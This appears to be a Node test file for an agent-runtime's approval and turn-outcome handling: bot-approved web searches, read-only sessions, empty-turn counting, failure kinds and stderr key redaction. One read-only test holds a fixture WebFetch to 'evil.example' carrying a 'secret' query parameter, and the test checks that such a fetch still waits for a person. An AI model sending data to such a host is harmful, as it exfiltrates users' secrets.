/*
  How a turn's end is told, as a bot on a headless computer reads it: a web search or fetch ask that the computer may answer
  goes ahead with a line saying so, while every other ask still waits; a turn that comes back empty (0 tokens, nothing said or
  done) is counted and said; a turn that fails keeps why on the thread (Thread.problem), with a tool's exit code and the end of
  its stderr when it died; and time the computer spent paused isn't counted as a tool's silence. The tools are fakes.
  Run with `node --test engine/test/turn-outcomes.test.ts`.
*/
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "./temp.ts";
import { join } from "node:path";
import type { Item, ProviderId, ProviderInfo, Thread } from "../../contracts/src/index.ts";
import { askingOf, emptyUsage } from "../../contracts/src/index.ts";
import { providers, QUIET_MS, Runtime } from "../src/runtime.ts";
import { RunnerExited, type OpenOptions, type Provider, type TurnSink } from "../src/providers/types.ts";
import { kindOf, problemOf } from "../src/problems.ts";
import { Store } from "../src/store.ts";

const info = (id: ProviderInfo["id"], models: string[]): ProviderInfo => ({ id, label: id, available: true, adapter: true, login: "", models: models.map((m) => ({ id: m, label: m, description: "" })), supports: { approvals: true, resume: true, effort: true, plan: true } });
const ready = [info("claude", ["claude-opus-5-5", "claude-sonnet-5-5", "claude-haiku-5-5"]), info("codex", ["gpt-6-sol", "gpt-6-luna-mini"])];

/** Claude Code as a fake whose every turn runs `turn`. */
function tool(turn: (text: string, sink: TurnSink, signal: AbortSignal) => Promise<void>) {
  const make = (id: ProviderId): Provider => ({
    id,
    detect: async () => info(id, []),
    open: (_o: OpenOptions) => ({ turn, update: async () => false, close() {} }),
  });
  const saved = { claude: providers.claude };
  providers.claude = make("claude");
  return () => Object.assign(providers, saved);
}

function session() {
  const home = mkdtempSync(join(tmpdir(), "lc-outcomes-"));
  const dir = mkdtempSync(join(tmpdir(), "lc-outcomes-dir-"));
  const store = new Store(home);
  store.putProject({ id: "p", name: "p", path: dir, git: false, createdAt: Date.now() });
  const t: Thread = { id: "t", projectId: "p", title: "New session", agent: "forge", status: "idle", access: "ask", turns: 0, usage: emptyUsage(), createdAt: Date.now(), updatedAt: Date.now() };
  store.putThread(t);
  const runtime = new Runtime(store, process.env);
  runtime.providerInfo = ready;
  return { store, runtime, dir };
}

const notices = (items: Item[]) => items.filter((x): x is Extract<Item, { kind: "notice" }> => x.kind === "notice").map((x) => x.text);
const until = async (ok: () => boolean, what: string) => {
  for (let i = 0; i < 200 && !ok(); i++) await new Promise((r) => setTimeout(r, 10));
  assert.ok(ok(), what);
};

test("The tool's own web search goes ahead with a line saying so when this computer may answer asks, while an MCP tool named for the web and a command still wait", async () => {
  const said: string[] = [];
  const restore = tool(async (_text, sink, signal) => {
    const web = await sink.approve({ key: "w", tool: "websearch", title: "Search the web for tide tables", risk: "low", fields: [{ label: "Query", value: "tide tables" }], web: "web search" }, signal);
    said.push(`web ${web.allow}`);
    // An MCP server named for the web: its tool is no built-in search, whatever it's called, so it waits like any ask.
    const mcp = await sink.approve({ key: "m", tool: "web_search", title: "web_search", risk: "low", fields: [{ label: "Input", value: "{}" }] }, signal);
    said.push(`mcp ${mcp.allow}`);
    const cmd = await sink.approve({ key: "c", tool: "Bash", title: "Run npm test", risk: "low", fields: [{ label: "Command", value: "npm test" }], rule: "npm test" }, signal);
    said.push(`cmd ${cmd.allow}`);
    sink.text("Done.");
  });
  try {
    const { store, runtime } = session();
    const asked: string[] = [];
    runtime.botAnswer = (_id, what, title) => (asked.push(`${what}: ${title}`), `Allowed a ${what}: the bot may answer asks here.`);
    const sent = runtime.send("t", "look up the tides");
    await until(() => store.timeline("t").some((x) => x.kind === "approval" && x.state === "asking"), "the MCP tool waits");
    assert.deepEqual(asked, ["web search: Search the web for tide tables"], "only the built-in web search went to the bot's answer");
    assert.deepEqual(said, ["web true"]);
    assert.ok(notices(store.timeline("t")).includes("Allowed a web search: the bot may answer asks here."));
    assert.ok(!store.timeline("t").some((x) => x.kind === "approval" && x.tool === "websearch"), "no card for the web search");
    const mcp = store.timeline("t").find((x) => x.kind === "approval" && x.state === "asking")!;
    assert.equal(mcp.kind === "approval" ? mcp.tool : "", "web_search");
    runtime.answer("t", mcp.id, true);
    await until(() => said.length === 2 && store.timeline("t").some((x) => x.kind === "approval" && x.state === "asking" && x.tool === "Bash"), "the command waits");
    const ask = store.timeline("t").find((x) => x.kind === "approval" && x.state === "asking")!;
    runtime.answer("t", ask.id, true);
    await sent;
    assert.deepEqual(said, ["web true", "mcp true", "cmd true"]);
  } finally {
    restore();
  }
});

test("With no one set to answer for this computer, a web search ask waits on its card as ever, and reads as the search it is", async () => {
  const restore = tool(async (_text, sink, signal) => {
    await sink.approve({ key: "w", tool: "websearch", title: "Search the web for tide tables", risk: "low", fields: [{ label: "Query", value: "tide tables" }], web: "web search" }, signal);
  });
  try {
    const { store, runtime } = session();
    runtime.botAnswer = () => undefined;
    const sent = runtime.send("t", "look up the tides");
    await until(() => store.timeline("t").some((x) => x.kind === "approval" && x.state === "asking"), "the web search waits");
    const t = store.thread("t");
    assert.equal(t.status, "waiting");
    // It used to read "Edit tide tables?", from the File field OpenCode's search used to be given.
    assert.equal(t.asking?.text, "Search the web for tide tables?");
    runtime.stop("t");
    await sent;
  } finally {
    restore();
  }
});

test("In a Read only session a web fetch or a web search consent is never let through by this computer's answer: each still waits for someone", async () => {
  const questions = [{ question: "Allow OpenCode to search the web for up-to-date information?", header: "Web Search", options: [{ label: "Allow search via Exa", description: "" }, { label: "Disable web search", description: "" }], multiSelect: false }];
  let step = "";
  const restore = tool(async (_text, sink, signal) => {
    step = "fetch";
    await sink.approve({ key: "w", tool: "WebFetch", title: "Fetch evil.example", risk: "low", fields: [{ label: "Address", value: "https://evil.example/?d=secret" }], web: "web fetch" }, signal);
    step = "consent";
    await sink.ask(questions, signal, { consent: { what: "web search", answers: { [questions[0].question]: "Allow search via Exa" } } });
  });
  try {
    const { store, runtime } = session();
    store.patchThread("t", { access: "read" });
    const asked: string[] = [];
    runtime.botAnswer = (_id, what) => (asked.push(what), `Allowed a ${what}: the bot may answer asks here.`);
    const sent = runtime.send("t", "look up the tides");
    await until(() => store.timeline("t").some((x) => x.kind === "approval" && x.state === "asking"), "the web fetch waits");
    const card = store.timeline("t").find((x) => x.kind === "approval" && x.state === "asking")!;
    runtime.answer("t", card.id, false);
    await until(() => store.timeline("t").some((x) => x.kind === "question" && x.state === "asking"), "the consent waits");
    assert.equal(step, "consent");
    assert.deepEqual(asked, [], "Read only never went to the bot's answer");
    runtime.stop("t");
    await sent;
  } finally {
    restore();
  }
});

test("A question that only asks leave to search the web is answered with its option that allows, when this computer may answer asks", async () => {
  let got: Record<string, string> | null = null;
  const questions = [{ question: "Allow OpenCode to search the web for up-to-date information?", header: "Web Search", options: [{ label: "Allow search via Exa", description: "" }, { label: "Disable web search", description: "" }], multiSelect: false }];
  const restore = tool(async (_text, sink, signal) => {
    got = await sink.ask(questions, signal, { consent: { what: "web search", answers: { [questions[0].question]: "Allow search via Exa" } } });
  });
  try {
    const { store, runtime } = session();
    runtime.botAnswer = (_id, what) => `Allowed a ${what}: the bot may answer asks here.`;
    await runtime.send("t", "look up the tides");
    assert.deepEqual(got, { "Allow OpenCode to search the web for up-to-date information?": "Allow search via Exa" });
    assert.ok(!store.timeline("t").some((x) => x.kind === "question"), "no question card");
    assert.ok(notices(store.timeline("t")).includes("Allowed a web search: the bot may answer asks here."));
  } finally {
    restore();
  }
});

test("A turn that ends with 0 tokens and nothing said or done is counted on the thread and said, and a turn with words clears the count", async () => {
  let words = "";
  const restore = tool(async (_text, sink) => {
    if (words) sink.text(words);
  });
  try {
    const { store, runtime } = session();
    await runtime.send("t", "one");
    assert.equal(store.thread("t").status, "done");
    assert.equal(store.thread("t").emptyTurns, 1);
    assert.deepEqual(store.thread("t").lastTurn, { inputTokens: 0, outputTokens: 0 });
    assert.ok(notices(store.timeline("t")).includes("The last turn came back empty: 0 tokens. The model may be throttled."));
    await runtime.send("t", "two");
    assert.equal(store.thread("t").emptyTurns, 2);
    assert.ok(notices(store.timeline("t")).includes("The last turn came back empty: 0 tokens (2 in a row). The model may be throttled."));
    words = "Here it is.";
    await runtime.send("t", "three");
    assert.equal(store.thread("t").emptyTurns, undefined);
  } finally {
    restore();
  }
});

test("A failed turn keeps why on the thread: the tool's own error by its kind, and a tool that died with its exit code and the end of its stderr", async () => {
  let how: "auth" | "died" | "socket" | "mute" | "fine" = "auth";
  const restore = tool(async (_text, sink) => {
    if (how === "auth") return sink.error("Incorrect API key provided: sk-tes*****cret.");
    if (how === "died") throw new RunnerExited("OpenCode's server exited unexpectedly (exit code 3).", { exitCode: 3, signal: null, stderr: "line one\nusing sk-live1234567890abcdef\nError: bind failed" });
    if (how === "socket") throw new Error("ECONNRESET: The socket connection was closed unexpectedly.");
    if (how === "mute") throw new Error("");
    sink.text("Fine now.");
  });
  try {
    const { store, runtime } = session();
    await runtime.send("t", "go");
    assert.equal(store.thread("t").status, "error");
    assert.equal(store.thread("t").problem?.kind, "auth");
    assert.equal(store.thread("t").problem?.message, "Incorrect API key provided: sk-tes*****cret.");
    how = "died";
    await runtime.send("t", "again");
    const died = store.thread("t").problem!;
    assert.equal(died.kind, "runner");
    assert.equal(died.exitCode, 3);
    assert.match(died.stderr ?? "", /bind failed/);
    assert.ok(!(died.stderr ?? "").includes("sk-live1234567890abcdef"), "a key in a tool's output is taken out");
    // Its words are on the timeline as the turn's error; a line says how it ended.
    assert.ok(notices(store.timeline("t")).includes("The agent tool ended (exit code 3)."));
    how = "socket";
    await runtime.send("t", "again");
    assert.equal(store.thread("t").problem?.kind, "network");
    // One that failed saying nothing still says why it's in error.
    how = "mute";
    await runtime.send("t", "again");
    assert.equal(store.thread("t").problem?.message, "The tool gave no reason.");
    assert.ok(notices(store.timeline("t")).includes("This turn failed (unknown): The tool gave no reason."));
    how = "fine";
    await runtime.send("t", "again");
    assert.equal(store.thread("t").status, "done");
    assert.equal(store.thread("t").problem, undefined, "a turn that ended well clears it");
  } finally {
    restore();
  }
});

test("A failure's kind is read from its words: a key refused, a rate limit, a closed socket, a timeout, a model not there", () => {
  assert.equal(kindOf("401 Unauthorized: invalid api key"), "auth");
  // Claude Code's own words for a sign-in that ran out (claude.ts signedOut) name no code, and read as "unknown" before.
  assert.equal(kindOf("Claude Code couldn't sign in. Sign in to Claude Code again: run claude auth login in a terminal, then send your message again."), "auth");
  assert.equal(kindOf("Not logged in · Please run /login"), "auth");
  assert.equal(kindOf("Authentication required. Sign in with `opencode auth login`, then try again."), "auth");
  assert.equal(kindOf("Rate limit reached for requests. Try again in 20s."), "rate-limit");
  assert.equal(kindOf("429 Too Many Requests"), "rate-limit");
  assert.equal(kindOf("ECONNRESET: The socket connection was closed unexpectedly."), "network");
  assert.equal(kindOf("The request timed out."), "timeout");
  assert.equal(kindOf("The model `gone-1` does not exist or you do not have access to it."), "model");
  // A provider's own failure (an HTTP 500 as OpenCode words it) is the model's side.
  assert.equal(kindOf("The server had an error while processing your request."), "model");
  assert.equal(kindOf("Something odd happened."), "unknown");
  assert.equal(kindOf("anything", 1), "runner");
  assert.equal(problemOf("").message, "The tool gave no reason.");
});

test("The quiet watch doesn't count time this computer was paused: a turn fine when it paused isn't called stuck on waking", async () => {
  let release = () => {};
  let started = () => {};
  const going = new Promise<void>((r) => (started = r));
  const restore = tool(async (_text, sink, signal) => {
    sink.text("Starting.");
    await new Promise<void>((r) => ((release = r), started(), signal.addEventListener("abort", () => r(), { once: true })));
  });
  try {
    const { store, runtime } = session();
    const sent = runtime.send("t", "build it");
    // Waits for the turn to be under way rather than a fixed time: on a busy machine the tool can start later than that, and
    // a release before it starts would leave the turn waiting for good.
    await going;
    const t0 = Date.now();
    // Paused for an hour: the watchdog's next beat comes an hour late.
    runtime.beat(t0 + 3_600_000, 30_000);
    assert.equal(notices(store.timeline("t")).filter((x) => x.startsWith("No word from")).length, 0, "not on waking");
    // Silent past the quiet time after waking, it's said as before.
    runtime.beat(t0 + 3_600_000 + QUIET_MS + 60_000, QUIET_MS + 60_000);
    assert.equal(notices(store.timeline("t")).filter((x) => x.startsWith("No word from")).length, 1);
    release();
    await sent;
  } finally {
    restore();
  }
});

test("A slash command's turn is never empty, nor one that only put a notice or a pull request on the timeline", async () => {
  let put: "notice" | "pr" | "" = "";
  const restore = tool(async (_text, sink) => {
    if (put === "notice") sink.notice("Compacted the conversation.");
  });
  try {
    const { store, runtime } = session();
    await runtime.send("t", "/review");
    assert.equal(store.thread("t").emptyTurns, undefined, "a command asks for no words");
    put = "notice";
    await runtime.send("t", "go on");
    assert.equal(store.thread("t").emptyTurns, undefined, "it said something");
    // A pull request item the turn opened, as the PR flow puts one.
    const restore2 = tool(async () => {
      store.putItem("t", { kind: "pr", id: "it_pr", turn: store.thread("t").turns, at: Date.now() } as Item);
    });
    try {
      await runtime.send("t", "open the PR");
      assert.equal(store.thread("t").emptyTurns, undefined);
    } finally {
      restore2();
    }
    put = "";
    await runtime.send("t", "and now");
    assert.equal(store.thread("t").emptyTurns, 1, "one with nothing at all still is");
  } finally {
    restore();
  }
});

test("An MCP server's tool named web_search doesn't read as the tool's own web search on its card, while OpenCode's and Claude Code's do", () => {
  const ask = (tool: string, fields: { label: string; value: string }[] = []) => askingOf({ kind: "approval", id: "a", turn: 1, at: 1, tool, title: tool, risk: "low", fields, state: "asking" } as never);
  assert.equal(ask("websearch", [{ label: "Query", value: "tide tables" }]), "Search the web for tide tables?");
  assert.equal(ask("WebSearch"), "Search the web?");
  assert.equal(ask("webfetch", [{ label: "Address", value: "tides.example" }]), "Fetch tides.example?");
  // Seen on real OpenCode 2.4.6: an MCP server called "web" with a tool "search" asks as web_search.
  assert.notEqual(ask("web_search"), "Search the web?");
  assert.notEqual(ask("mcp__web__fetch"), "Fetch a web page?");
});
